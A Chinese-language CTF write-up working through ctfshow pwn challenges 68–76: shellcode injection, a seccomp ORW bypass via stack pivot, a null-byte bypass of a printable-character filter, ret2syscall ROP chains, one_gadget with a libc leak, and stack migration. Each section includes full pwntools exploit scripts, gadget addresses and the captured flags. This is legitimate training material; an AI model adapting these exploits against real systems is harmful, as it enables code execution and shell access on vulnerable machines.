一样的啊，就是上一题的64位，这个没有任何区别，只需要改一下context.arch而已，说明我们的shellcode构造方式，别的没啥不一样了

```
from pwn import *
context(arch="amd64",log_level="debug")
io=remote("pwn.challenge.ctf.show",28141)

io.recvuntil("location: ")
addr = eval(io.recvuntil("\n",drop=True))
shellcode=asm(shellcraft.sh())
payload1=b"\x90"*1336+shellcode
io.recvuntil("?\n> ")
io.sendline(payload1)

shell=addr+0x2D+668
payload2=hex(shell)
io.sendline(payload2)
io.interactive()
```

![](./images/169.webp)

ctfshow{ad024c12-ec46-454b-8424-7c01cfc9c416}

## pwn69

![](./images/170.webp)

保护：

![](./images/171.webp)

欸？什么保护都没有吗

![](./images/172.webp)

main函数里存在这样子一个栈溢出，而且很好溢出，大概给我们留了0x18的位置

![](./images/173.png)

但。。什么是ORW？

先看看什么叫ORW吧

### ORW是什么

![](./images/174.webp)

ORW就是open、read和write的缩写啊

一般是加了个沙箱

![](./images/175.webp)

禁用了一些内容，使我们没那么容易得到flag

在ctf的pwn题中一般有两种函数调用方式实现沙盒机制，第一种是采用prctl函数调用，第二种是使用seccomp库函数

主要是两种函数，即prtcl()函数和seccomp()函数的调用

![](./images/176.webp)

![](./images/177.webp)

可以看到prctl()函数主要就看第一个参数options

然后seccomp()函数初始化，第二个参数为0表示白名单模式，参数为0x7fff0000U则为黑名单模式

第一个参数是初始化返回值，第三个参数是对应的系统调用号，0–>read/1–>write/2–>open/60–>exit

第四个参数是限制的个数，0就不限制

大概就是这样子，然后靠这俩函数最后搞出个ORW

![](./images/178.webp)

![](./images/179.webp)

一般用mmap直接给权限？总之这一题算是被说中了，就是溢出大小太小了

本题是seccomp的类型

我们可以先利用seccomp-tools dump ./pwn69看看每个区的权限

![](./images/180.webp)

还要先提权

我们来看看这个seccomp的内容

首先是说这边检测到了这个系统的arch是X86_64架构的，也就是 64位 x86 架构 ，没问题

由于这边架构正确，所以开始往下走

A = sys_number把A的内容寄存为系统调用号

接着if (A < 0x40000000) goto 0005检查是不是属于某个范围的规则。具体来说，`0x40000000` 表示系统调用号的上限，如果小于这个值，程序将跳转到第 0005 行。

注意这边第四行是： 如果系统调用号不是 `0xffffffff`，则跳到第 0010 行（返回 KILL）

所以我们第0003步就应该小于这个值，然后飞过危险的0004行

而后边几行全部都是看系统调用号是不是rwo，如果是就跳到第0009行

0009行是好的，会return allow

剩下的都是被过滤的

总而言之这个seccomp-tools确实是蛮好用的

![](./images/181.webp)

大概了解这种ORW的题型之后，我们来看看怎么做题吧

![](./images/182.webp)

这边果然有一个mmap函数，给的是6的权限，也就是wx，可写可执行，在0x123000的位置长0x1000

后边三个函数，一一看看

![](./images/183.webp)

第一个就是沙箱函数，进去就是四条规则

所以我们只能用read，write和open这三条命令来得到flag

![](./images/184.webp)

第二个函数是setbuf函数

把标准输入、输出、错误的缓冲统统关了，避免数据滞留在缓冲区

![](./images/185.webp)

最后就是这个小小的栈溢出点

这边太小了，想要大的我们肯定要转战去mmap定义的那块地儿去

我们先在需要干的其实就是首先把最后的shellcode塞在mmap那边，然后跳到mmap那边去

先看看最后的shellcode怎么设立

```
shellcode=asm(shellcraft.open("./ctfshow_flag"))
shellcode+=asm(shellcraft.read(3,mmap_ar,0x100))
shellcode+=asm(shellcraft.write(1,mmap_ar,0x100))
```

shellcode由于只能用这个orw的，所以大概就是这样子三步了，先开，然后读，读完写出来

![](./images/186.webp)

后边我们的问题就是怎么过去，怎么跳到mmap那边去

将栈的内容传输到一个可执行的内存区域

我们一般用的就是栈枢轴

![](./images/187.webp)

通过将栈指针rsp调整到其他的可执行区域来让栈指向那边

所以我们的栈溢出就是用来干这个事情的

我们先填shellcode，把shellcode放进去先，然后填满缓冲区，然后可以操控返回地址了

接着控制修改返回地址为jmp_rsp，执行的时候会跳转到rsp指向的地方

我们最后只要让rsp指向一开始，注意这边我需要多回溯8个，因为要覆盖掉返回地址

我们直接把rsp-0x30，回溯30个，也就是0x28+8，那直接回归我们一开始放shellcode的地方了

![](./images/188.webp)

我们回溯了0x30位置的rsp后，跳到rsp就行了，然后就重头开始干一遍了，发现头这边有个shellcode，然后就执行去了

这个shellcode里边我们放的是跳到mmap地址的东西，读也读过去

所以明确任务了，我们这边需要先把asm(shellcraft.read(0, mmap_ar, 0x100)) + asm(“mov rax, 0x123000; jmp rax”))放进去，然后用a填满缓冲区，接着写返回地址为rsp，最后来调整栈指针，使其回溯0x30个，执行第一个shellcode去

最后就是一些细枝末节的东西了，比如jmp_rsp是多少

直接ROPgadget –binary “pwn69” –only “jmp|rsp”即可

![](./images/189.webp)

所以最后是0x0400a01

好我们开始写代码吧

```
from pwn import *
context(arch="amd64",log_level="debug")
io=remote("pwn.challenge.ctf.show",28283)

mmap=0x123000
jmp_rsp=0x400a01

shellcode1=asm(shellcraft.read(0,mmap,0x100))+asm("mov rax,0x123000; jmp rax")
payload=shellcode1.ljust(0x28,b'a')+p64(jmp_rsp)+asm('sub rsp,0x30; jmp rsp')
io.recvuntil("to do\n")
io.sendline(payload)

shellcode2=asm(shellcraft.open("./ctfshow_flag"))
shellcode2+=asm(shellcraft.read(3,mmap,0x100))
shellcode2+=asm(shellcraft.write(1,mmap,0x100))
io.sendline(shellcode2)

io.interactive()
```

![](./images/190.webp)

ctfshow{3c12e521-487b-4c05-a2df-04129cf19c59}

## pwn70

![](./images/191.webp)

我盲猜一波这个是刚刚的题目差不多的，但是要我们自己搞

刚刚其实也是自己搞吧？虽然我是看着wp一步步做下来的

有/flag，我估计还是个ORW题目

保护：

![](./images/192.webp)

不对啊！怎么开了栈金丝雀啊

![](./images/193.webp)

能用seccomp-tools欸，我看好像只有有这个函数的才能用这个工具，别的都会直接执行源文件

看上去只过滤了execve执行函数而已

![](./images/194.webp)

主函数不让反编译啊，大致看看，这边有个is_printable函数

![](./images/195.webp)

这是可以反编译的

进去可以看到这边只允许可打印字符通过

有点像pwn66那道题

这边的for函数也是以strlen作为循环次数评判的

所以我们完全可以以”\x00”来开头然后直接避开其检测

看见\x00，strlen就以为自己统计完了，然后这个for循环就贼短就直接没了

好那后边我们直接连上shellcode就是了

```
from pwn import *
context(arch="amd64",log_level="debug")
io=remote("pwn.challenge.ctf.show",28226)

shellcode=asm(shellcraft.cat("/flag"))
payload=b"\x00B\x00"+shellcode
io.recvuntil(" name:\n")
io.sendline(payload)
io.interactive()
```

![](./images/196.webp)

ctfshow{8850bdf7-bf00-43f4-8be2-9fc309a2175d}

## pwn71

![](./images/197.webp)

保护：

![](./images/198.webp)

开了NX，但是是静态环境，ret2syscall的一大特点

好了，这一题都是新知识了，什么是ret2syscall

![](./images/199.webp)

噢原来ret2系列都是主要执行system(“/bin/sh”)来提权

但是不同程序情况不一样

ret2syscall属于程序中不存在system(“/bin/sh/“)的代码段，不存在合适的可执行段进行恶意代码的执行，**但是程序是静态链接，且程序中中存在代码片段，拼接可组成系统调用的情况**

![](./images/200.webp)

这边是最简单的最低程度的知识理解程度，说的比较浅，知识告诉你当你把系统调用号eax写入0xb，然后第一个参数ebx指向/bin/sh，ecx和edx都是0，这个时候执行int 0x80这个发射按钮，就能执行系统调用

有点太浅了，为什么能这样子做到呢？

![](./images/201.webp)

主要还是由于syscall这个函数系统调用的特性，就是我们的Linux在x86上的系统调用通过的就是这个int 0x80执行的，当执行int 0x80时，就会调用系统，但哪个呢？就要通过系统调用号来区分入口函数

所以我们需要把系统调用号存入EAX，然后把函数的参数延后全部输完，最后int 0x80

*冷知识：execve的系统调用号就是0xb

大概就是这样子的意思吧

好了知道的差不多了，我们就是要把4个寄存器都合我心意填完就是了

先看看我们程序的四个寄存器

```
ROPgadget --binary ./pwn71 --only "pop|ret"|grep eax
ROPgadget --binary ./pwn71 --only "pop|ret"|grep ebx
```

![](./images/202.webp)

大概就是这个命令

eax=0x80bb196

然后后边继续

![](./images/203.webp)

欸都在这边了

ebx_ecx_edx=0x806eb90

ebx是用来传参的，后边跟着的就是接下来要传进去的ecx和edx

ebx里边传/bin/sh，然后剩下的ecx和edx里边要传入0

这边找一下有没有/bin/sh

ROPgadget –binary “pwn71” –string”/bin/sh”

![](./images/204.webp)

有的嗷，在0x080be408

好了，我们知道最后要传什么到哪里了

先溢出，然后构造好几个寄存器，最后int 0x80就行

![](./images/205.webp)

int 0x80也是现成的，就在0x08049421这边

好现在都齐了，找一下偏移量

这边我们参照pwn60的找偏移量方法，直接看看不见

> ![](./images/206.webp)

![](./images/207.webp)

步骤一样的，可以看到偏移量为112

OK齐了，写代码，注意这边传给那个三个参数的时候由于栈的结构特性需要反着先写第三个，然后再是第二个第一个（主要这寄存器也是反着来的啊，所以写成edx_ecx_ebx或许会更好）

```
from pwn import *
context(arch="i386",log_level="debug")
io=remote("pwn.challenge.ctf.show", 28311)

eax=0x80bb196
ebx_ecx_edx=0x806eb90
bin_sh=0x080be408
int_0x80=0x08049421
padding=112

payload=b"a"*padding+p32(eax)+p32(0xb)+p32(ebx_ecx_edx)+p32(0)+p32(0)+p32(bin_sh)+p32(int_0x80)
io.sendline(payload)

io.interactive()
```

![](./images/208.webp)

ctfshow{b68cd853-b6f7-49c7-8c85-e7bd7b8ce7ef}

## pwn72

![](./images/209.webp)

保护：

![](./images/210.webp)

依旧是ret2syscall，只开了NX然后是静态的

![](./images/211.webp)

这题似乎是删去了/bin/sh的内容，也就是说这东西要我们自己找了

![](./images/212.webp)

![](./images/213.webp)

这边可以看到eax和ebx都在

eax=0x080bb2c6

edx_ecx_ebx=0x0806ecb0

> ![](./images/214.webp)
>
> int 0x80也还在
>
> int_0x80=0x08049421

这边的int 0x80还不能直接这样子搜，这个不对

要去ida->search->sequence of bytes来查找80CD的方式找到不同地址的int 80

![](./images/215.webp)

搜索结果如上图

![](./images/216.webp)

这边首先要确定看Instruction栏，看看是不是真正的int 0x80，而非拿来比较的80CD

然后是看Function，确定用途

这边可以看到有个直接就是sysinfo的，直接启用系统调用了 ，所以我们选用的是这一个

int_0x80=0x0806f350

![](./images/217.webp)

![](./images/218.webp)

按照上题同样做法，很容易确定我们的偏移量为44，直接cyclic就找到了

所以我们现在只缺了/bin/sh字符串的内容

只要找到即可

![](./images/219.webp)

这边考虑在bss利用read函数写入

![](./images/220.webp)

bss字段可写可读

bss_addr=0x080EAF80

我们可以一开始先利用一次ret2syscall来调用read(0, bss_addr,0x10)

eax写上系统调用号，在32位里read函数是0x3

这边确实是要确定一下32位和64位的差别

后边再调用一次

等于拼拼图构造了俩函数

read(0,bss_addr,0x10)

execve(bss_addr,0,0)

所以我们构造完payload之后sendline过去，然后要再sendline一个bss内部的内容，也就是b’/bin/sh\x00’最后写个终止符，保证其写到这边就结束

```
from pwn import *
context(arch="i386",log_level="debug")
io=remote("pwn.challenge.ctf.show", 28262)

eax=0x080bb2c6
edx_ecx_ebx=0x0806ecb0
int_0x80=0x0806f350
bss_addr=0x080EAF80

payload=b"a"*44+p32(eax)+p32(0x3)+p32(edx_ecx_ebx)+p32(0x10)+p32(bss_addr)+p32(0)+p32(int_0x80)
payload+=p32(eax)+p32(0xb)+p32(edx_ecx_ebx)+p32(0)+p32(0)+p32(bss_addr)+p32(int_0x80)

io.sendline(payload)
io.sendline(b'/bin/sh\x00')

io.interactive()
```

![](./images/221.webp)

ctfshow{5d2ddcb8-d403-43d9-9708-566ff9160f58}

## pwn73

![](./images/222.webp)

？还有福利题的吗

保护：

![](./images/223.webp)

还是NX静态，有点像还是ret2syscall

但是这边让我们用一把梭，可以注意到这种开了NX然后静态链接的题目的确是很适合直接用ROPgadget一把梭

我们很容易在主函数的show函数中找到栈溢出的点

ROPgadget –binary pwn73 –ropchain

直接让ROPgadget帮我们搞出来

![](./images/224.webp)

其实我感觉基础的ret2syscall就是都可以直接拿来ropgadget一把梭的

两者的要求几乎差不多

但是ropgadget应该只能做一点最基础的

![](./images/225.webp)

直接就出来了

溢出要我们自己写一下

![](./images/226.webp)

![](./images/227.webp)

0x18+4

可能是python或者pwntools版本的问题，ropgadget生成的pack无法正常运行，我们简单替换为p32()即可

```
from struct import pack
from pwn import *
context(arch="i386",log_level="debug")
io=remote("pwn.challenge.ctf.show",28231)
padding=0x18+4

# Padding goes here
p = b'a'*padding
p += p32(0x0806f02a) # pop edx ; ret
p += p32(0x080ea060) # @ .data
p += p32(0x080b81c6) # pop eax ; ret
p += b'/bin'
p += p32(0x080549db) # mov dword ptr [edx], eax ; ret
p += p32(0x0806f02a) # pop edx ; ret
p += p32(0x080ea064) # @ .data + 4
p += p32(0x080b81c6) # pop eax ; ret
p += b'//sh'
p += p32(0x080549db) # mov dword ptr [edx], eax ; ret
p += p32(0x0806f02a) # pop edx ; ret
p += p32(0x080ea068) # @ .data + 8
p += p32(0x08049303) # xor eax, eax ; ret
p += p32(0x080549db) # mov dword ptr [edx], eax ; ret
p += p32(0x080481c9) # pop ebx ; ret
p += p32(0x080ea060) # @ .data
p += p32(0x080de955) # pop ecx ; ret
p += p32(0x080ea068) # @ .data + 8
p += p32(0x0806f02a) # pop edx ; ret
p += p32(0x080ea068) # @ .data + 8
p += p32(0x08049303) # xor eax, eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0807a86f) # inc eax ; ret
p += p32(0x0806cc25) # int 0x80

payload=p

io.sendline(payload)
io.interactive()
```

![](./images/228.webp)

ctfshow{9cf31bb0-b980-4fac-8391-af96c03e33e1}

## pwn74

![](./images/229.webp)

保护：

![](./images/230.webp)

我超，全开动态

这边主要感觉是教学什么是one_gadget的

搜一下吧先

![](./images/231.webp)

![](./images/232.webp)

这就是个直接在libc里搜索可以直接拿来提权的代码片段的工具，这些代码片段只要满足特定条件就能直接拿来得到shell，算是刚刚一把梭的麻烦一点版本

当存在libc泄露，知道libc版本的时候，我们就可以利用one_gadget来快速控制指令寄存器开启shell。这种不用像ret2libc那样去逐个构造寄存器的值来实现系统调用，而是拿libc中现成的函数，直接用。

所以我们要先知道libc版本，然后去找到其得到shell需要满足的条件

![](./images/233.png)

这边可以看到我们的puts是从6C0开始的

我们利用网站先找找这玩意的libc版本是多少

[libc搜索链接](https://libc.blukat.me/)

![](./images/234.webp)

当然也可以直接ldd pwn74，可以发现是使用的`libc.so.6` ，对应本地文件的位置`/lib/x86_64-linux-gnu/libc.so.6`

![](./images/235.webp)

所以这边我们利用one_gadget看看需要满足的条件

one_gadget /lib/x86_64-linux-gnu/libc.so.6

![](./images/236.webp)

这里constraints里面就是我们要使用这个gadget需要满足的条件

![](./images/237.webp)

我们可以先gdb动调，给main函数打断点之后r过去

然后用x/s来看看这个地方是不是NULL

这边可以看到我们的第三个情况是对的

one_gadget=0x10a2fc

当然我们也可以一个个尝试，不行就换，不过感觉有点蠢

然后就能找到真正的execve地址，这个是偏移地址，是需要加上我们基地址变成真实地址才行的

所以我们这边需要先泄露出libc基址

我们放到ida先

![](./images/238.webp)

![](./images/239.webp)

在ida里可以看到我们这边直接printf出了printf的真实地址，直接泄露出来了

我们只需截取就能得到其真实地址，之后再去减掉其偏移地址就能得到基地址了

所以先截取print_addr=int(io.recvuntil(“ “),16)

如此一来

libc=ELF(“/lib/x86_64-linux-gnu/libc.so.6”)

libc_base=print_addr-libc.symbols[‘printf’]

我们也就得到了基地址

所以我们可以在这边编写代码

注意前边截取完调成int，然后后边send前再调成str

否则前边加减不了，后边传输不了

```
from pwn import *
context(arch="amd64",log_level="debug")
io=remote("pwn.challenge.ctf.show",28126)
libc=ELF("/lib/x86_64-linux-gnu/libc.so.6")

io.recvuntil("this:")
print_addr=int(io.recv(14),16)
libc_base=print_addr-libc.symbols['printf']

one_gadget=0x10a2fc
one_gadget_final=libc_base+one_gadget

io.recvuntil("?\n")
io.sendline(str(one_gadget_final))

io.interactive()
```

![](./images/240.webp)

ctfshow{45c18652-bd54-4748-8b48-ad96e2dae207}

## pwn75

![](./images/241.webp)

保护：

![](./images/242.webp)

开了NX的动态32位pwn

![](./images/243.webp)

这边可以看到栈溢出的部分限制输入0x30，然而溢出需要0x28+4

也就是说，溢出部分后我们只能写4个字符

这其实是很多比赛都在考的一部分，很多比赛都故意把栈搞的很小，一部分是限制输入的shellcode长度，而另一部分我想或许就是本题涉及的知识点——栈迁移

在开始本题前依旧是喜闻乐见的知识点思考环节，这边放一下何神强推的文章，[链接](https://blog.csdn.net/weixin_39529207/article/details/123005057)

甚至为我们再次叙述了栈溢出的本质，说的确实很好

![](./images/244.webp)

![](./images/245.webp)

所以若是遇到了栈太小的情况，即栈已经没有我们的容身之处，我们就只能迁移开来，去别的地方进行操作

![](./images/246.webp)

我们在调用foo函数的时候主要做的是三件事

1，牢记foo结束之后返回哪边

2，牢记上层函数的栈底

3，牢记foo函数栈开始的地方

![](./images/247.webp)

然后foo结束之后，会调用leave和ret两条指令

这两条指令干的活就像之前的逆过程一样

1，清空栈，还原栈空间

2，还原栈底

3，还原执行流

而在这个过程中，栈顶指针的内容由ebp寄存器控制

但ebp是可以被篡改的

篡改的话，mov esp，ebp之后，esp也**有可能**会被篡改

从而之后pop eip的eip与执行流也被篡改

这就是攻击的漏洞

![](./images/248.webp)

为什么说有可能，是因为这边有顺序啊，一般肯定难改啊

但是扭曲顺序不就是了

我们把栈上的内容换为leave ret的地址

直接返回到leave函数地址，从而我们可以执行两次leave，一次ret

所以这边pop ebp之后，eip会再干一次mov操作

所以我们就可以先改再mov，这样子连过去改esp，把他骗到别的地方去了

这也就是栈迁移的内容了

### 栈迁移的具体步骤

![](./images/249.webp)

![](./images/250.webp)

![](./images/251.webp)

具体的步骤如图，来两次了

首先我们需要确定缓冲区变量溢出的时候至少能覆盖俩位置，就是意思是不能太小，小到完全没有那根本就搞不了，这边有4个位置，算是正好

接下来第二步找我们迁移到哪里去，记这个地方为HijackAddr，这个要具体题目具体分析

![](./images/252.webp)

第三步找一段leave ret gadget的地址，记这个地方叫LeaveRetAddr

```
ROPgadget --binary ./pwn75 --only "leave|ret"
```

![](./images/253.webp)

确定在0x080484d5的地方

LeaveRetAddr=0x080484d5

![](./images/254.webp)

（其实这上边任意一个都一样）

第四步，设置缓冲区变量，使其将栈上 ebp 覆盖为 HijackAddr-4，将 ret 覆盖为LeaveRetAddr

第五步开始执行指令，共6条，两个Leave-Ret序列：

**第一阶段：**

1，执行指令：mov esp, ebp，还原栈顶指针至当前函数栈底；此时 esp 指向栈上被篡改的 ebp 数据，即 HijackAddr-4；（让esp指向ebp先）

2，执行指令：pop ebp，将篡改的HijackAddr-4放入 ebp 寄存器内；此时 esp 上移，指向栈上被篡改的 ret 数据（相当于leave，这边在往ebp里塞东西，塞我们会ret到leave的位置）

3，执行指令：pop eip，将LeaveRetAddr放入eip寄存器内，篡改执行流，以执行第二遍leave指令；（相当于ret，跳到leave指令处，载入第二步塞进去的地址，准备第二次leave）

**第二阶段：**

4，执行指令（第二遍的leave指令）：mov esp, ebp，将HijackAddr-4移入 esp 寄存器内，即栈顶指针被劫持指向了 HijackAddr-4，发生了栈的迁移；（再一次指向ebp，发现被变了，栈也就迁移过去了）

5，执行指令（第二遍的leave指令）：pop ebp，无实际效用，ebp寄存器仍为HijackAddr-4，但此时esp 被拉高4个字节，指向HijackAddr；（第二个leave，但已经无意义了）

6，执行指令：pop eip，将HijackAddr移入eip 内，成功篡改执行流至shellcode区域；（我们现在返回ret，就会迎来我们的HiJackAddr地址，也就是我们放Shellcode的地方）

第六步就是提权执行了

### 栈迁移的实施条件

![](./images/255.webp)

### 就题论题

好了我们大概理解之后就可以开始就题论题了

这边我们在ida是可以看到system的

我们只需要写/bin/sh就好

![](./images/256.webp)

![](./images/257.webp)

system=0x8048400

![](./images/258.webp)

我们的劫持目标地址，即最终目的地HiJackAddr为缓冲区变量 s 的起始地址。要计算这一地址，可采取 栈上ebp + 偏移量的方法

栈上ebp可由 printf 函数泄露得到

而偏移量的确定则需要进行调试分析

如图所示，我们动调在第二个read这边之后设置断点，r过来，然后先正常输入，第二次输入的时候仅输入 aaaa 进行定位

![](./images/259.webp)

这样子之后就能看看了

直接stack 30看看栈情况

![](./images/260.webp)

由图可知，此时 esp 位于 0xffffcf10 处，即缓冲区变量开头的’aaaa’，ebp寄存器位于 0xffffcf38，而该地址所存内容，即栈上 ebp 为 0xffffcf48，为上层main函数的old ebp。old ebp 与 缓冲区变量 相距 0x38，这说明只要使用 printf 泄露出攻击时栈上ebp所存地址，将该地址减去0x38即为 s 的准确地址，即栈迁移最终要劫持到的地方。

我们的代码要先截获old_ebp，然后去减0x38，最后把这个值递给ebp，从而传给esp

```
from pwn import *
context(arch='i386',log_level='debug')
io = remote("pwn.challenge.ctf.show",28297)

elf = ELF('./pwn75')
system = elf.plt['system']
#system=0x8048400(都一样)
LeaveRetAddr=0x080484d5

io.recvuntil('codename:')
payload1=b'a'*0x1D+b'zhaodaonile'
#是一样的，加起来28个字符就行，用ljust也一样，为了做个坐标，好发完之后截取
io.send(payload1)
io.recvuntil('zhaodaonile')
old_ebp=u32(io.recv(4).ljust(4,b'\x00'))
HiJackAddr=old_ebp-0x38
#算出HiJackAddr了

payload2=(p32(system)+b'aaaa'+p32(HiJackAddr+12)+b'/bin/sh\x00').ljust(0x28,b'a')+p32(HiJackAddr-4)+p32(LeaveRetAddr)
io.recvuntil('do?')
io.send(payload2)
io.interactive()
```

`p32(HiJackAddr+12)`: 这是`system`函数的参数。它指向字符串`/bin/sh`的地址。`HiJackAddr+12`的计算逻辑是：`HiJackAddr`是迁移后的新栈顶，从新栈顶开始跳过`p32(system)`（4字节）和`b'aaaa'`（4字节）以及`p32(HiJackAddr+12)`本身这4个字节的地址，总共12字节，正好指向后面的`/bin/sh`字符串。

其实就是32位传参，精准找到/bin/sh之后把这个传过去

补满28个之后，写上HiJackAddr的前4位，这玩意会被弹到ebp里，然后弹给esp，准备好第二次leave，这边减4是为了保证从ROP链的开头开始执行

最后把返回地址覆盖为第二次leave就好

![](./images/261.webp)

终于完成了！！！！！！！！

ctfshow{16f47ea2-9a94-43c7-9dbb-4fea7eeda47a}

还有需要注意的是我们这边只能用send函数，不能用sendline去传

### pwntools中send和sendline的区别

<https://www.cnblogs.com/ZIKH26/articles/15855666.html>

## pwn76

![](./images/262.webp)

保护：

![](./images/263.webp)

欸？静态，开了栈金丝雀？

开了栈金丝雀估计就要绕绕了，跟题目说的一样，得理清逻辑

尝试运行一下看看：

![](./images/264.webp)

![](./images/265.webp)

这是什么哈希，看起来是假的

ida看看吧还是

![](./images/266.webp)

![](./images/267.webp)

这边可以看到程序里就有现成的后门函数

我们只要能进到这个correct函数里，然后做到让input等于0xDEADBEEF就行了

这怎么那么像逆向啊

好理一下程序在干啥

一开始读取0x30以内的输入，然后进Base64Decode函数

![](./images/268.webp)

函数执行后，解码出的原始数据长度保存在返回值 `v7`中，而解码后的数据本身则存放在由指针 `v5`所指向的内存位置里。Base64编码常用于将二进制数据转换为可打印的ASCII字符，以便于传输。这里进行解码是为了还原用户输入的原始数据。

接着去进行长度校验与数据复制：程序检查解码后的数据长度是否大于0xC（即十进制的12）。如果超过12字节，就会输出 “Input Error!”。

只有长度不超过12字节时，程序才会将解码后的数据复制到一个全局变量input中。

最后进行验证

程序调用auth函数对复制到input中的数据进行验证。如果 auth函数返回1，则调用我们的后门函数，这很可能意味着成功获取了flag

![](./images/269.webp)

![](./images/270.webp)

等等，我再想想，脑子要烧起来了
